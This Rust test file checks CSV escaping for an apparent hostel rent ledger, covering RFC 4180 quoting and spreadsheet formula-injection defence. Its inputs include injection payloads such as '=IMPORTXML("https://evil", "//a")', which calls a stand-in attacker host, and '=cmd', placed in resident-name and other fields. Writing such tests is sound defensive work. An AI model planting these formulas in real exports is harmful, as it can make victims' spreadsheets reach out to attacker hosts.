use hostel_shared::{escape_csv_field, format_ledger_csv, LedgerCsvRow, LEDGER_CSV_HEADER};

#[test]
fn escape_csv_field_neutralizes_formula_injection_and_strips_nul() {
    assert_eq!(escape_csv_field("=cmd"), "'=cmd");
    assert_eq!(escape_csv_field("+1+1"), "'+1+1");
    assert_eq!(escape_csv_field("-2-3"), "'-2-3");
    assert_eq!(escape_csv_field("@SUM(A1)"), "'@SUM(A1)");
    assert_eq!(escape_csv_field("\t=1"), "'\t=1");
    assert_eq!(escape_csv_field("\r+1"), "\"'\r+1\"");
    assert_eq!(escape_csv_field("  =SUM(A1)"), "'  =SUM(A1)");
    assert_eq!(escape_csv_field(" +42"), "' +42");
    assert_eq!(escape_csv_field("\t -1"), "'\t -1");
    assert_eq!(escape_csv_field("\n@foo"), "\"'\n@foo\"");
    assert_eq!(escape_csv_field("A\0B"), "AB");
    assert_eq!(escape_csv_field("\0=cmd"), "'=cmd");
    assert_eq!(escape_csv_field(""), "");
    assert_eq!(escape_csv_field("Aarav Sharma"), "Aarav Sharma");
    assert_eq!(escape_csv_field("8500.00"), "8500.00");
}

#[test]
fn escape_csv_field_quotes_rfc4180_special_characters() {
    assert_eq!(escape_csv_field("Alice, Jr."), "\"Alice, Jr.\"");
    assert_eq!(escape_csv_field("O\"Brien"), "\"O\"\"Brien\"");
    assert_eq!(escape_csv_field("line1\nline2"), "\"line1\nline2\"");
    assert_eq!(escape_csv_field("line1\r\nline2"), "\"line1\r\nline2\"");
    assert_eq!(
        escape_csv_field("=IMPORTXML(\"https://evil\", \"//a\")"),
        "\"'=IMPORTXML(\"\"https://evil\"\", \"\"//a\"\")\""
    );
}

#[test]
fn format_ledger_csv_emits_crlf_header_for_empty_rows_and_escapes_rows() {
    assert_eq!(format_ledger_csv(&[]), format!("{LEDGER_CSV_HEADER}\r\n"));

    let rows = vec![
        LedgerCsvRow {
            room_no: "101".to_owned(),
            bed_no: "1".to_owned(),
            resident_id: "11111111-1111-1111-1111-111111111111".to_owned(),
            resident_name: "=IMPORTXML(\"https://evil\",\"//a\")".to_owned(),
            month_year: "December 2026".to_owned(),
            status: "pending".to_owned(),
            amount_due: "8500.00".to_owned(),
            amount_paid: "0.00".to_owned(),
            due_date: "2026-12-08".to_owned(),
            payment_method: "upi".to_owned(),
            upi_reference: "UTR,123".to_owned(),
        },
        LedgerCsvRow {
            room_no: "102".to_owned(),
            bed_no: "2".to_owned(),
            resident_id: "22222222-2222-2222-2222-222222222222".to_owned(),
            resident_name: "  +SUM(1,2)".to_owned(),
            month_year: "December 2026".to_owned(),
            status: "paid".to_owned(),
            amount_due: "8500.00".to_owned(),
            amount_paid: "8500.00".to_owned(),
            due_date: "2026-12-08".to_owned(),
            payment_method: String::new(),
            upi_reference: "A\0B".to_owned(),
        },
    ];

    let csv = format_ledger_csv(&rows);
    let expected = format!(
        "{LEDGER_CSV_HEADER}\r\n\
         101,1,11111111-1111-1111-1111-111111111111,\"'=IMPORTXML(\"\"https://evil\"\",\"\"//a\"\")\",December 2026,pending,8500.00,0.00,2026-12-08,upi,\"UTR,123\"\r\n\
         102,2,22222222-2222-2222-2222-222222222222,\"'  +SUM(1,2)\",December 2026,paid,8500.00,8500.00,2026-12-08,,AB\r\n"
    );
    assert_eq!(csv, expected);
}
